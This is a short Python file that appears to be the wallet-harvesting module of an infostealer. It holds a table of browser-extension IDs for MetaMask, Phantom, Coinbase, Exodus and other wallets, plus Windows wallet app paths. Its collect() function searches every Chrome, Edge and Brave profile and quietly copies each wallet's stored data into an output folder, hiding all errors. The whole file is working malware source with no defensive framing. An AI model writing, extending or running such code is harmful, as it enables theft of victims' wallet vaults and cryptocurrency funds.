import os, shutil

EXTENSIONS = {
    "MetaMask": "nkbihfbeogaeaoehlefnkodbefgpgknn",
    "Trust Wallet": "egjidjbpglichdcondbcbdnbeeppgdph",
    "Phantom": "bfnaelmomeimhlpmgjnjophhpkkoljpa",
    "Atomic": "fhmfhmklhkbnkoolhffnhhllokbmphh",
    "Coinbase": "hnfanknocfeofbddgcijnmhnfnkdnaad",
    "Exodus": "aholpfdialjgjfhomihkjbmgjidlcdno",
}
APP_PATHS = [
    os.path.expandvars(r"%APPDATA%\Exodus"),
    os.path.expandvars(r"%APPDATA%\Atomic"),
    os.path.expandvars(r"%APPDATA%\Coinbase"),
    os.path.expandvars(r"%APPDATA%\Trust Wallet"),
    os.path.expandvars(r"%LOCALAPPDATA%\MetaMask"),
]

def _safe_copytree(src, dst):
    try:
        shutil.copytree(src, dst, dirs_exist_ok=True)
    except Exception:
        pass

def collect(out_dir: str):
    wdir = os.path.join(out_dir, "wallets")
    os.makedirs(wdir, exist_ok=True)
    for name, ext_id in EXTENSIONS.items():
        for root in [
            os.path.expandvars(r"%LOCALAPPDATA%\Google\Chrome\User Data"),
            os.path.expandvars(r"%LOCALAPPDATA%\Microsoft\Edge\User Data"),
            os.path.expandvars(r"%LOCALAPPDATA%\BraveSoftware\Brave-Browser\User Data"),
        ]:
            if not os.path.isdir(root):
                continue
            for prof in os.listdir(root):
                p = os.path.join(root, prof, "Local Extension Settings", ext_id)
                if os.path.isdir(p):
                    _safe_copytree(p, os.path.join(wdir, name, prof))
    for ap in APP_PATHS:
        if os.path.isdir(ap):
            _safe_copytree(ap, os.path.join(wdir, os.path.basename(ap)))
